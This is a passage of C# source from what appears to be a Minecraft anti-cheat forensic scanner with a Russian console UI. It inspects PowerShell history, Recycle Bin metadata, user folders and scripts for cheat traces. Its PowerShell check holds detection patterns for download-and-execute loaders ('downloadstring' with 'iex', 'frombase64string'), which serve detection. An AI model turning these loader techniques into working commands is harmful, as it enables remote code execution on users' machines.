                                    }
                                    alerts.Add(ha);
                                }
                            }
                            else if (low.Contains("frombase64string") || (low.Contains("downloadstring") && (low.Contains("iex") || low.Contains("invoke-expression"))) || low.Contains("idlelib"))
                            {
                                if (seenCmd.Add("loader|" + low))
                                {
                                    ForensicAlert ha = MakeAlert("pshistory", "high", "[PowerShell History] Подозрительная команда загрузки/инжекта!", Truncate(ln, 160), psHist, File.GetLastWriteTime(psHist));
                                    int cFrom = Math.Max(0, i - 12), cTo = Math.Min(lines.Length - 1, i + 12);
                                    for (int ci = cFrom; ci <= cTo; ci++) ha.ContextLines.Add(string.Format("{0} {1,5} │ {2}", ci == i ? ">>" : "  ", ci + 1, lines[ci]));
                                    alerts.Add(ha);
                                }
                            }
                            else
                            {
                                SigDef sig = MatchDiskSignature(ln);
                                if (sig != null && sig.Severity == "high" && seenCmd.Add("sig|" + sig.Pattern))
                                {
                                    ForensicAlert ha = MakeAlert("pshistory", "high", "[PowerShell History] Упоминание чита: " + sig.Label, Truncate(ln, 160), psHist, File.GetLastWriteTime(psHist));
                                    int cFrom = Math.Max(0, i - 12), cTo = Math.Min(lines.Length - 1, i + 12);
                                    for (int ci = cFrom; ci <= cTo; ci++) ha.ContextLines.Add(string.Format("{0} {1,5} │ {2}", ci == i ? ">>" : "  ", ci + 1, lines[ci]));
                                    alerts.Add(ha);
                                }
                            }
                        }
                    }
                }
            }
            catch { }
        }

        // Parse Windows $Recycle.Bin $I* metadata files (Vista/Win10/Win11 binary format!)
        private static void ScanRecycleBin(List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            foreach (DriveInfo drive in DriveInfo.GetDrives())
            {
                if (drive.DriveType != DriveType.Fixed || !drive.IsReady) continue;
                string rb = Path.Combine(drive.RootDirectory.FullName, "$Recycle.Bin");
                if (!Directory.Exists(rb)) continue;
                try
                {
                    foreach (string sidDir in Directory.GetDirectories(rb))
                    {
                        try
                        {
                            foreach (string iFile in Directory.GetFiles(sidDir, "$I*"))
                            {
                                string origPath; DateTime delTime;
                                if (ParseRecycleBinIFile(iFile, out origPath, out delTime))
                                {
                                    string low = origPath.ToLowerInvariant();
                                    string ext = Path.GetExtension(low);
                                    bool recentDel = (DateTime.Now - delTime).TotalHours <= 48;
                                    SigDef sig = MatchDiskSignature(origPath);

                                    if (sig != null)
                                    {
                                        alerts.Add(MakeAlert("recycle", "high", "[Корзина] Удалённый чит: " + sig.Label,
                                            "Файл найден в Корзине! Исходный путь восстановлен из $I-метаданных.", origPath, delTime));
                                        AddTimeline(timeline, delTime, "Корзина", "Удалён файл (ЧИТ: " + sig.Label + ")", origPath, "high");
                                    }
                                    else if (recentDel && (ext == ".jar" || ext == ".dll" || ext == ".ahk" || ext == ".amc" || ext == ".py" || ext == ".pyw" || low.Contains("\\mods\\") || low.Contains("\\resourcepacks\\")))
                                    {
                                        alerts.Add(MakeAlert("recycle", "medium", "[Корзина] Недавно удалён мод/скрипт (" + ext + ")",
                                            "Удалён за последние 48 часов — проверьте содержимое Корзины!", origPath, delTime));
                                        AddTimeline(timeline, delTime, "Корзина", "Удалён мод/скрипт", origPath, "medium");
                                    }
                                }
                            }
                        }
                        catch { }
                    }
                }
                catch { }
            }
        }

        private static bool ParseRecycleBinIFile(string path, out string originalPath, out DateTime deletedAt)
        {
            originalPath = "";
            deletedAt = DateTime.MinValue;
            try
            {
                byte[] b = File.ReadAllBytes(path);
                if (b.Length < 28) return false;
                long ver = BitConverter.ToInt64(b, 0);
                long ft = BitConverter.ToInt64(b, 16);
                if (ft > 0) deletedAt = DateTime.FromFileTime(ft);
                if (ver == 1 && b.Length >= 26)
                {
                    originalPath = Encoding.Unicode.GetString(b, 24, b.Length - 24).TrimEnd('\0');
                    return !string.IsNullOrEmpty(originalPath);
                }
                if (ver == 2 && b.Length >= 32)
                {
                    int charLen = BitConverter.ToInt32(b, 24);
                    int byteLen = Math.Min(charLen * 2, b.Length - 28);
                    if (byteLen > 0)
                    {
                        originalPath = Encoding.Unicode.GetString(b, 28, byteLen).TrimEnd('\0');
                        return !string.IsNullOrEmpty(originalPath);
                    }
                }
            }
            catch { }
            return false;
        }

        private static void ScanUserFoldersAndMacros(List<ForensicAlert> alerts)
        {
            string user = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string[] folders = new string[]
            {
                Path.Combine(user, "Downloads"),
                Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory),
                Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
                Path.GetTempPath()
            };
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (string folder in folders)
            {
                if (string.IsNullOrEmpty(folder) || !Directory.Exists(folder)) continue;
                int md = folder.Equals(Path.GetTempPath(), StringComparison.OrdinalIgnoreCase) ? 0 : 1;
                ScanFolderShallow(folder, 0, md, seen, alerts);
            }
        }

        private static void ScanFolderShallow(string dir, int depth, int maxDepth, HashSet<string> seen, List<ForensicAlert> alerts)
        {
            try
            {
                foreach (string file in Directory.GetFiles(dir))
                {
                    if (!seen.Add(file)) continue;
                    string fn = Path.GetFileName(file);
                    string ext = Path.GetExtension(fn).ToLowerInvariant();

                    // Flag mouse macro files (.amc Bloody/X7, .ahk AutoHotkey, .mgn)
                    if (ext == ".amc" || ext == ".ahk" || ext == ".mgn")
                    {
                        alerts.Add(MakeAlert("files", "medium", "Обнаружен файл макроса/скрипта (" + ext + ")",
                            "Макросы мыши (Bloody/X7/AutoHotkey) часто используются для автокликера и комбо.", file, File.GetLastWriteTime(file)));
                        continue;
                    }

                    // Inspect recent .py / .pyw / .ps1 scripts for obfuscated Python/IDLE injectors!
                    if (ext == ".py" || ext == ".pyw" || ext == ".ps1")
                    {
                        try
                        {
                            FileInfo fi = new FileInfo(file);
                            if (fi.Length > 20 && fi.Length < 1024 * 1024 && (DateTime.Now - fi.LastWriteTime).TotalDays <= 14)
                            {
                                string txt = ReadSharedText(file);
                                string obf = LiveMemoryScanner.DetectObfuscatedPythonLoader(txt);
                                if (obf != null)
                                {
                                    alerts.Add(MakeAlert("python", "high", "[Скрипт-инжектор] Обнаружен обфусцированный Python-лоадер!", obf, file, fi.LastWriteTime));
                                    continue;
                                }
                            }
                        }
                        catch { }
                    }

                    if (ext == ".jar" || ext == ".exe" || ext == ".dll" || ext == ".zip" || ext == ".rar" || ext == ".7z" || ext == ".cfg" || ext == ".json")
                    {
                        SigDef sig = MatchDiskSignature(fn);
                        if (sig != null)
                        {
                            string dl = JarStaticAnalyzer.ReadZoneIdentifierUrl(file);
                            string det = "Найден подозрительный файл на диске." + (string.IsNullOrEmpty(dl) ? "" : " Скачан с: " + dl);
                            alerts.Add(MakeAlert("files", sig.Severity, "[Файл] " + sig.Label, det, file, File.GetLastWriteTime(file)));
                        }
                    }
                }
                if (depth < maxDepth)
                {
                    foreach (string sub in Directory.GetDirectories(dir))
                    {
                        string dn = Path.GetFileName(sub);
                        if (dn.StartsWith(".") && MatchDiskSignature(dn) == null) continue;
                        if (dn.Equals("node_modules", StringComparison.OrdinalIgnoreCase)) continue;
                        ScanFolderShallow(sub, depth + 1, maxDepth, seen, alerts);
                    }
                }
            }
            catch { }
        }

        private static ForensicAlert MakeAlert(string src, string sev, string title, string detail, string path, DateTime ts)
        {
            ForensicAlert a = new ForensicAlert();
            a.Source = src; a.Severity = sev; a.Title = title; a.Detail = detail; a.Path = path;
            a.Timestamp = ts > DateTime.MinValue ? ts.ToString("yyyy-MM-dd HH:mm:ss") : "";
            return a;
        }

        private static string Truncate(string s, int max)
        {
            if (string.IsNullOrEmpty(s)) return "";
            s = s.Trim();
            return s.Length <= max ? s : s.Substring(0, max) + "...";
        }
    }

    // ========================================================================
    // Minimalist Pastel Console UI ("enjoy"): Centered Logo, Dancing Stickman,
    // and Real Mouse-Clickable Tabs via Win32 ReadConsoleInput
    // ========================================================================
    public static class EnjoyConsoleUi
    {
        private const int STD_INPUT_HANDLE = -10;
        private const int STD_OUTPUT_HANDLE = -11;
        private const uint ENABLE_VIRTUAL_TERMINAL_PROCESSING = 0x0004;
        private const uint ENABLE_MOUSE_INPUT = 0x0010;
        private const uint ENABLE_WINDOW_INPUT = 0x0008;
        private const uint ENABLE_QUICK_EDIT_MODE = 0x0040;
        private const uint ENABLE_EXTENDED_FLAGS = 0x0080;

        [StructLayout(LayoutKind.Sequential)]
        private struct COORD { public short X; public short Y; }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct KEY_EVENT_RECORD
        {
            public int bKeyDown;
            public ushort wRepeatCount;
            public ushort wVirtualKeyCode;
            public ushort wVirtualScanCode;
            public char UnicodeChar;
            public uint dwControlKeyState;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct MOUSE_EVENT_RECORD
        {
            public COORD dwMousePosition;
            public uint dwButtonState;
            public uint dwControlKeyState;
            public uint dwEventFlags;
        }

        [StructLayout(LayoutKind.Explicit, CharSet = CharSet.Unicode)]
        private struct INPUT_RECORD
        {
            [FieldOffset(0)] public ushort EventType;
            [FieldOffset(4)] public KEY_EVENT_RECORD KeyEvent;
            [FieldOffset(4)] public MOUSE_EVENT_RECORD MouseEvent;
            [FieldOffset(4)] public COORD WindowSizeEvent;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GetStdHandle(int nStdHandle);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GetConsoleMode(IntPtr hConsoleHandle, out uint lpMode);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetConsoleMode(IntPtr hConsoleHandle, uint dwMode);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool ReadConsoleInput(IntPtr hConsoleInput, [Out] INPUT_RECORD[] lpBuffer, uint nLength, out uint lpNumberOfEventsRead);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool OpenClipboard(IntPtr hWndNewOwner);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool EmptyClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetClipboardData(uint uFormat, IntPtr hMem);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool CloseClipboard();

        // Restrained Swiss-Monochrome 24-bit ANSI Palette (Zero Dots, Zero Boxes, Zero Slop)
        private const string RST     = "\x1b[0m";
        private const string BOLD    = "\x1b[1m";
        private const string C_WHITE = "\x1b[38;2;244;244;245m"; // #f4f4f5 crisp white
        private const string C_TEXT  = "\x1b[38;2;200;200;208m"; // #c8c8d0 calm silver
        private const string C_MUTED = "\x1b[38;2;122;122;134m"; // #7a7a86 neutral zinc
        private const string C_DIM   = "\x1b[38;2;76;76;86m";    // #4c4c56 quiet graphite
        private const string C_LINE  = "\x1b[38;2;46;46;54m";    // #2e2e36 hairline rule
        private const string C_RED   = "\x1b[38;2;217;83;83m";   // #d95353 matte crimson
        private const string C_AMBER = "\x1b[38;2;204;152;62m";  // #cc983e matte ochre
        private const string C_GREEN = "\x1b[38;2;82;172;114m";  // #52ac72 matte green
        private const string BG_SEL  = "\x1b[48;2;26;26;32m";    // subtle selected row tint
        private const string BG_HOV  = "\x1b[48;2;20;20;25m";    // whisper hover tint

        private static readonly string[] EnjoyLetters = new string[] { "e", "n", "j", "o", "y" };
        private static readonly int[] DotOrder = new int[] { 0, 1, 2, 3, 4, 3, 2, 1 };

        private static bool _vtEnabled;
        private static volatile bool _animRunning;
        private static volatile string _animStatus = "";
        private static Thread _animThread;

        public static bool IsInteractiveTty()
        {
            try { return !Console.IsInputRedirected && !Console.IsOutputRedirected && Console.WindowWidth >= 48; }
            catch { return false; }
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetConsoleOutputCP(uint wCodePageID);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetConsoleCP(uint wCodePageID);

        public static void InitAnsi()
        {
            if (_vtEnabled) return;
            try
            {
                SetConsoleOutputCP(65001);
                SetConsoleCP(65001);
                IntPtr hOut = GetStdHandle(STD_OUTPUT_HANDLE);
                uint mode;
                if (GetConsoleMode(hOut, out mode))
                {
                    SetConsoleMode(hOut, mode | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
                    _vtEnabled = true;
                }
            }
            catch { }
        }

        private static int SafeWidth()
        {
            try { int w = Console.WindowWidth; return w > 44 ? w : 96; }
            catch { return 96; }
        }

        private static int SafeHeight()
        {
            try { int h = Console.WindowHeight; return h > 16 ? h : 30; }
            catch { return 30; }
        }

        private static string CleanOneLine(string s)
        {
            if (string.IsNullOrEmpty(s)) return "";
            StringBuilder sb = new StringBuilder(s.Length);
            for (int i = 0; i < s.Length; i++)
            {
                char c = s[i];
                if (c == '\r' || c == '\n' || c == '\t') sb.Append(' ');
                else if (c >= 32) sb.Append(c);
            }
            return sb.ToString();
        }

        private static string Fit(string s, int width)
        {
            s = CleanOneLine(s);
            if (width <= 0) return "";
            if (s.Length > width) return width > 1 ? s.Substring(0, width - 1) + "…" : s.Substring(0, width);
            return s.PadRight(width);
        }

        private static string Col(string ansi, string text)
        {
            return _vtEnabled ? (ansi + text + RST) : text;
        }

        private static void AppendCenteredLine(StringBuilder sb, string text, string color, int w)
        {
            text = CleanOneLine(text);
            if (text.Length >= w - 2) text = text.Substring(0, Math.Max(1, w - 3)) + "…";
            int pad = Math.Max(0, (w - text.Length) / 2);
            sb.Append(' ', pad).Append(Col(color, text)).Append(_vtEnabled ? "\x1b[K\n" : "\n");
        }

        public static void DrawLogoHeader(bool isAdmin, int sigCount)
        {
            InitAnsi();
            int w = SafeWidth();
            int colW = Math.Min(64, Math.Max(46, w - 8));
            int pad = Math.Max(0, (w - colW) / 2);
            StringBuilder sb = new StringBuilder(512);
            if (IsInteractiveTty()) sb.Append("\x1b[H");
            sb.Append(_vtEnabled ? "\x1b[K\n\x1b[K\n" : "\n\n");
            string meta = string.Format("{0} · {1}", isAdmin ? "admin" : "user", sigCount);
            int gap = Math.Max(1, colW - 5 - meta.Length);
            sb.Append(' ', pad).Append(Col(BOLD + C_WHITE, "enjoy")).Append(' ', gap).Append(Col(C_DIM, meta)).Append(_vtEnabled ? "\x1b[K\n" : "\n");
            sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append(_vtEnabled ? "\x1b[K\n\x1b[K\n\x1b[J" : "\n\n");
            Console.Write(sb.ToString());
        }

        // Frameless Monochrome Loading Screen: plain white "e n j o y" + hopping dot + thin ping-pong bar + timer
        private static void RenderLoadingFrame(int step, string status, bool isAdmin, int sigCount, TimeSpan elapsed)
        {
            int w = SafeWidth();
            int h = SafeHeight();
            int topPad = Math.Max(3, (h - 7) / 2);
            int activeIdx = DotOrder[step % DotOrder.Length];

            StringBuilder sb = new StringBuilder(1024);
            sb.Append("\x1b[?25l\x1b[H");
            for (int i = 0; i < topPad; i++) sb.Append("\x1b[K\n");

            int wordLen = 9;
            int wPad = Math.Max(0, (w - wordLen) / 2);
            sb.Append(' ', wPad + activeIdx * 2).Append(Col(BOLD + C_WHITE, "•")).Append("\x1b[K\n");

            sb.Append(' ', wPad);
            for (int i = 0; i < EnjoyLetters.Length; i++)
            {
                sb.Append(Col(i == activeIdx ? (BOLD + C_WHITE) : C_DIM, EnjoyLetters[i]));
                if (i < EnjoyLetters.Length - 1) sb.Append(' ');
            }
            sb.Append("\x1b[K\n\x1b[K\n");

            int barW = Math.Min(36, Math.Max(22, w - 16));
            int bPad = Math.Max(0, (w - barW) / 2);
            int travel = Math.Max(1, barW - 5);
            int rawPos = step % (travel * 2);
            int pos = rawPos <= travel ? rawPos : (travel * 2 - rawPos);
            sb.Append(' ', bPad);
            for (int i = 0; i < barW; i++)
                sb.Append((i >= pos && i < pos + 5) ? Col(C_WHITE, "━") : Col(C_LINE, "─"));
            sb.Append("\x1b[K\n\x1b[K\n");

            string timer = string.Format("{0:00}:{1:00}", (int)elapsed.TotalMinutes, elapsed.Seconds);
            string st = CleanOneLine(string.IsNullOrEmpty(status) ? "проверка" : status);
            if (st.Length > Math.Max(16, w - 16)) st = st.Substring(0, Math.Max(15, w - 17)) + "…";
            string sub = st + "  ·  " + timer;
            AppendCenteredLine(sb, sub, C_MUTED, w);
            sb.Append("\x1b[J");
            Console.Write(sb.ToString());
        }

        public static void StartDancer(string initialStatus, bool isAdmin, int sigCount)
        {
            _animStatus = initialStatus ?? "";
            if (!IsInteractiveTty()) { InitAnsi(); return; }
            InitAnsi();
            _animRunning = true;
            Stopwatch sw = Stopwatch.StartNew();
            _animThread = new Thread(delegate()
            {
                int step = 0;
                while (_animRunning)
                {
                    try { RenderLoadingFrame(step, _animStatus, isAdmin, sigCount, sw.Elapsed); } catch { }
                    step++;
                    Thread.Sleep(140);
                }
            });
            _animThread.IsBackground = true;
            _animThread.Start();
        }

        public static void SetDancerStatus(string status) { _animStatus = status ?? ""; }

        public static void StopDancer()
        {
            _animRunning = false;
            try { if (_animThread != null && _animThread.IsAlive) _animThread.Join(400); } catch { }
            try { if (IsInteractiveTty()) Console.Write("\x1b[?25h"); } catch { }
        }

        private class HitBox
        {
            public int Row;
            public int X1;
            public int X2;
            public string Id;
        }

        // Frameless Swiss-Monochrome Clickable Menu (Zero Boxes, Zero Flicker)
        public static string ShowClickableMenu(bool isAdmin, int sigCount)
        {
            InitAnsi();
            if (!IsInteractiveTty()) return "1";

            List<string[]> items = new List<string[]>();
            items.Add(new string[] { "1", "полная проверка пк", "ram · чужие процессы · двойной майн · python idle · prefetch · usn" });
            items.Add(new string[] { "2", "память и инжект в процессы", "jvm ram · 2x mc · gui-хосты · allocconsole · streambypass" });
            items.Add(new string[] { "3", "статика модов (.jar)", "байткод jvm · mixin · refmap · zone.identifier" });
            if (!isAdmin) items.Add(new string[] { "4", "запуск от администратора", "открывает prefetch, usn journal, dps ram и security log" });
            items.Add(new string[] { "d", "указать файл или папку", "выбрать .jar или папку mods вручную" });

            int selected = 0;
            IntPtr hIn = GetStdHandle(STD_INPUT_HANDLE);
            uint origInMode = 0;
            bool hasInMode = GetConsoleMode(hIn, out origInMode);
            if (hasInMode)
            {
                uint newMode = (origInMode & ~ENABLE_QUICK_EDIT_MODE) | ENABLE_EXTENDED_FLAGS | ENABLE_MOUSE_INPUT | ENABLE_WINDOW_INPUT;
                SetConsoleMode(hIn, newMode);
            }

            try
            {
                bool prevLeft = false;
                bool needRedraw = true;
                List<HitBox> boxes = new List<HitBox>();

                while (true)
                {
                    if (needRedraw)
                    {
                        needRedraw = false;
                        boxes = new List<HitBox>();
                        int w = SafeWidth();
                        int h = SafeHeight();
                        int colW = Math.Min(68, Math.Max(48, w - 8));
                        int pad = Math.Max(0, (w - colW) / 2);
                        int contentH = 5 + items.Count * 3;
                        int topPad = Math.Max(1, (h - contentH) / 2);

                        StringBuilder sb = new StringBuilder(3072);
                        sb.Append("\x1b[?25l\x1b[H");
                        int curRow = 0;
                        for (int i = 0; i < topPad; i++) { sb.Append("\x1b[K\n"); curRow++; }

                        string rightMeta = string.Format("{0} · {1} sigs · {2}", isAdmin ? "admin" : "user", sigCount, SignatureDatabase.SourceTag);
                        int hGap = Math.Max(1, colW - 5 - rightMeta.Length);
                        sb.Append(' ', pad).Append(Col(BOLD + C_WHITE, "enjoy")).Append(' ', hGap)
                          .Append(Col(isAdmin ? C_GREEN : C_DIM, rightMeta)).Append("\x1b[K\n"); curRow++;

                        sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\x1b[K\n"); curRow++;
                        sb.Append("\x1b[K\n"); curRow++;

                        for (int i = 0; i < items.Count; i++)
                        {
                            string key = items[i][0];
                            string title = items[i][1];
                            string sub = items[i][2];
                            bool isSel = (i == selected);
                            string keyHint = "[" + key + "]";
                            int titleAvail = colW - 5 - keyHint.Length;
                            string titleFit = Fit(title, titleAvail);

                            boxes.Add(new HitBox { Row = curRow, X1 = pad, X2 = pad + colW - 1, Id = key });
                            boxes.Add(new HitBox { Row = curRow + 1, X1 = pad, X2 = pad + colW - 1, Id = key });

                            sb.Append(' ', pad);
                            if (isSel)
                            {
                                sb.Append(BG_SEL).Append(C_WHITE).Append("▸ ").Append(BOLD).Append(titleFit).Append(RST)
                                  .Append(BG_SEL).Append("  ").Append(C_MUTED).Append(keyHint).Append(" ").Append(RST);
                            }
                            else
                            {
                                sb.Append("  ").Append(Col(C_TEXT, titleFit)).Append("  ").Append(Col(C_DIM, keyHint)).Append(" ");
                            }
                            sb.Append("\x1b[K\n"); curRow++;

                            string subFit = Fit(sub, colW - 3);
                            sb.Append(' ', pad);
                            if (isSel) sb.Append(BG_SEL).Append("  ").Append(C_MUTED).Append(subFit).Append(" ").Append(RST);
                            else sb.Append("  ").Append(Col(C_DIM, subFit)).Append(" ");
                            sb.Append("\x1b[K\n"); curRow++;

                            sb.Append("\x1b[K\n"); curRow++;
                        }

                        sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\x1b[K\n"); curRow++;
                        string foot = "клик мышкой  ·  ↑↓  ·  enter  ·  esc выход";
                        sb.Append(' ', pad).Append(Col(C_DIM, Fit(foot, colW))).Append("\x1b[K\x1b[J");
                        Console.Write(sb.ToString());
                    }

                    INPUT_RECORD[] recs = new INPUT_RECORD[1];
                    uint readCount;
                    if (!ReadConsoleInput(hIn, recs, 1, out readCount) || readCount == 0) continue;
                    INPUT_RECORD rec = recs[0];

                    if (rec.EventType == 0x0004) { needRedraw = true; continue; }

                    if (rec.EventType == 0x0001 && rec.KeyEvent.bKeyDown != 0)
                    {
                        ushort vk = rec.KeyEvent.wVirtualKeyCode;
                        char ch = char.ToLowerInvariant(rec.KeyEvent.UnicodeChar);
                        if (vk == 27 || ch == 'q') return "exit";
                        if (vk == 38) { selected = (selected - 1 + items.Count) % items.Count; needRedraw = true; continue; }
                        if (vk == 40) { selected = (selected + 1) % items.Count; needRedraw = true; continue; }
                        if (vk == 13) return items[selected][0];
                        for (int i = 0; i < items.Count; i++)
                            if (items[i][0].Length == 1 && items[i][0][0] == ch) return items[i][0];
                    }
                    else if (rec.EventType == 0x0002)
                    {
                        bool leftNow = (rec.MouseEvent.dwButtonState & 0x0001) != 0;
                        int mx = rec.MouseEvent.dwMousePosition.X;
                        int my = rec.MouseEvent.dwMousePosition.Y;

                        for (int i = 0; i < boxes.Count; i++)
                        {
                            if (my == boxes[i].Row && mx >= boxes[i].X1 && mx <= boxes[i].X2)
                            {
                                string hitKey = boxes[i].Id;
                                int idx = -1;
                                for (int k = 0; k < items.Count; k++) if (items[k][0] == hitKey) { idx = k; break; }
                                if (idx >= 0 && selected != idx) { selected = idx; needRedraw = true; }
                                if (leftNow && !prevLeft && rec.MouseEvent.dwEventFlags == 0) return hitKey;
                                break;
                            }
                        }
                        prevLeft = leftNow;
                    }
                }
            }
            finally
            {
                if (hasInMode) SetConsoleMode(hIn, origInMode);
                try { Console.Write("\x1b[?25h"); } catch { }
            }
        }

        private class UiRow
        {
            public string Badge;
            public string Color;
            public string Text;
            public string Meta;
            public string Detail;
            public int Rank;  // -1 pinned header, 0 red (high), 1 yellow (medium), 2 green (low), 3 info/muted
            public int Order;
            public RamMatch RamRef;
            public ModReport ModRef;
            public Finding FindingRef;
            public List<ForensicAlert> AlertRefs;
            public UiRow() { AlertRefs = new List<ForensicAlert>(); }
        }

        private static string SeverityToColor(string sev)
        {
            if (sev == "high") return C_RED;
            if (sev == "medium") return C_AMBER;
            if (sev == "low") return C_GREEN;
            return C_MUTED;
        }

        private static int ColorToRank(string col)
        {
            if (col == C_RED) return 0;
            if (col == C_AMBER) return 1;
            if (col == C_GREEN) return 2;
            return 3;
        }

        private static void SortRowsBySeverity(List<UiRow> rows)
        {
            for (int i = 0; i < rows.Count; i++) rows[i].Order = i;
            rows.Sort(delegate(UiRow a, UiRow b)
            {
                int c = a.Rank.CompareTo(b.Rank);
                if (c != 0) return c;
                return a.Order.CompareTo(b.Order);
            });
        }

        private static string StripVerbosePrefix(string title)
        {
            if (string.IsNullOrEmpty(title)) return "";
            string s = title.Trim();
            string[] prefixes = new string[]
            {
                "[BAM] Запускался чит/инструмент: ",
                "[PcaSvc] Запускался: ",
                "[PCA Win11] Запускался: ",
                "[ShimCache] След файла: ",
                "[ShellBags] Открывалась папка/файл: ",
                "[OpenSaveMRU] Открывалась папка/файл: ",
                "[RunMRU / TypedPaths] ",
                "[UserAssist] Запускался: ",
                "[MuiCache] След программы: ",
                "[Recent] Недавно открывался: ",
                "[JumpList] Открывался файл: ",
                "[Firewall] Программа выходила в сеть: ",
                "[AudioMixer] След программы: ",
                "[GPU Prefs] След программы: ",
                "[CrashDump/WER] След падения чита: ",
                "[Prefetch] Выполнялся EXE: ",
                "[Корзина] Удалённый чит: ",
                "[PowerShell History] Упоминание чита: ",
                "[Defender 5001] ",
                "[Defender 1116] ",
                "[Defender 1117] ",
                "[Defender История] ",
                "[Файл] ",
                "Папка конфига/чита: ",
                "Файл конфига/чита: ",
                "[JumpList] Удалённый файл после открытия: ",
                "[Python] Установлена библиотека инжекта/чтения памяти: ",
                "[Python] Установлена библиотека автокликера/макросов: "
            };
            for (int i = 0; i < prefixes.Length; i++)
            {
                if (s.StartsWith(prefixes[i], StringComparison.OrdinalIgnoreCase))
                {
                    s = s.Substring(prefixes[i].Length).Trim();
                    break;
                }
            }
            string[] subPrefixes = new string[]
            {
                "Модуль/программа ", "Внутренний класс чита ", "Элемент чита ", "Меню чита ",
                "Модуль ", "Чит-клиент ", "Чит-мод ", "Чит-лоадер ", "Скрипты/макросы "
            };
            for (int i = 0; i < subPrefixes.Length; i++)
            {
                if (s.StartsWith(subPrefixes[i], StringComparison.OrdinalIgnoreCase))
                {
                    s = s.Substring(subPrefixes[i].Length).Trim();
                    break;
                }
            }
            return s;
        }

        // Smart grouping: collapses repetitive traces of the same tool/cheat across PcaSvc/UserAssist/MuiCache/ShellBags into 1 clean row with sources & count!
        private static void AddGroupedAlerts(List<ForensicAlert> sourceAlerts, string defaultBadge, bool onlyHigh, List<UiRow> dest)
        {
            Dictionary<string, UiRow> groups = new Dictionary<string, UiRow>(StringComparer.OrdinalIgnoreCase);
            Dictionary<string, HashSet<string>> groupSources = new Dictionary<string, HashSet<string>>(StringComparer.OrdinalIgnoreCase);
            Dictionary<string, int> groupCounts = new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
            List<string> order = new List<string>();

            foreach (ForensicAlert a in sourceAlerts)
            {
                if (onlyHigh && a.Severity != "high") continue;
                string clean = StripVerbosePrefix(a.Title);
                string badge = !string.IsNullOrEmpty(defaultBadge) ? defaultBadge : (a.Source ?? "win").ToLowerInvariant();
                if (badge == "dualmc") badge = "2x mc";
                else if (badge == "hostinject") badge = "инжект";
                else if (badge == "antiss") badge = "анти-ss";
                else if (badge == "defender") badge = "defender";
                else if (badge == "eventlog") badge = "журнал";
                else if (badge == "browser") badge = "браузер";
                else if (badge == "resourcepack") badge = "ресурспак";
                else if (badge == "config") badge = "конфиг";
                else if (badge == "logs") badge = "логи";
                else if (badge == "console") badge = "консоль";
                else if (badge == "process" || badge == "window") badge = "процесс";

                string col = SeverityToColor(a.Severity);
                int rnk = ColorToRank(col);
                string key = badge + "|" + clean.ToLowerInvariant();

                if (!groups.ContainsKey(key))
                {
                    UiRow r = new UiRow();
                    r.Badge = badge;
                    r.Color = col;
                    r.Rank = rnk;
                    r.Text = clean;
                    r.Meta = "";
                    r.Detail = !string.IsNullOrEmpty(a.Path) && !string.IsNullOrEmpty(a.Detail)
                        ? (a.Path + " · " + a.Detail)
                        : (!string.IsNullOrEmpty(a.Path) ? a.Path : a.Detail);
                    groups[key] = r;
                    groupSources[key] = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                    groupCounts[key] = 0;
                    order.Add(key);
                }
                else
                {
                    if (rnk < groups[key].Rank) { groups[key].Rank = rnk; groups[key].Color = col; }
                }
                groups[key].AlertRefs.Add(a);
                if (!string.IsNullOrEmpty(a.Source)) groupSources[key].Add(a.Source.ToLowerInvariant());
                groupCounts[key] = groupCounts[key] + 1;
            }

            foreach (string k in order)
            {
                UiRow r = groups[k];
                int cnt = groupCounts[k];
                if (cnt > 1)
                {
                    r.Meta = "×" + cnt;
                    if (groupSources[k].Count > 1)
                    {
                        List<string> sl = new List<string>(groupSources[k]);
                        r.Text = r.Text + " (" + string.Join(", ", sl.ToArray()) + ")";
                    }
                }
                dest.Add(r);
            }
        }

        private static int CountTabItems(FullSsReport r, string tabId)
        {
            if (tabId == "ram")
            {
                int c = r.RunningToolsAlerts.Count;
                foreach (ProcessScanResult p in r.LiveProcesses) c += p.RamMatches.Count + p.SuspiciousDlls.Count + p.JvmFlagsAlerts.Count + p.UnbackedPeCount;
                return c;
            }
            if (tabId == "mods") return r.ForbiddenMods + r.SuspiciousMods;
            if (tabId == "windows")
            {
                List<UiRow> tmp = new List<UiRow>();
                AddGroupedAlerts(r.UsnAlerts, "usn", false, tmp);
                AddGroupedAlerts(r.WindowsTraceAlerts, "", false, tmp);
                return tmp.Count;
            }
            if (tabId == "browser") return r.BrowserDnsAlerts.Count + r.ResourcepackAlerts.Count + r.ConfigAlerts.Count + r.LogAlerts.Count;
            if (tabId == "timeline") return r.Timeline.Count;
            if (tabId == "alts") return r.AltAccounts.Count;
            if (tabId == "antiss") return r.AntiSsAlerts.Count;
            return r.TotalHighAlerts;
        }

        private static List<UiRow> BuildTabRows(FullSsReport r, string tabId)
        {
            List<UiRow> rows = new List<UiRow>();
            Func<string, string, string, string, string, UiRow> add = delegate(string b, string c, string t, string m, string d)
            {
                UiRow ur = new UiRow(); ur.Badge = b; ur.Color = c; ur.Rank = ColorToRank(c); ur.Text = t; ur.Meta = m ?? ""; ur.Detail = d ?? ""; rows.Add(ur);
                return ur;
            };
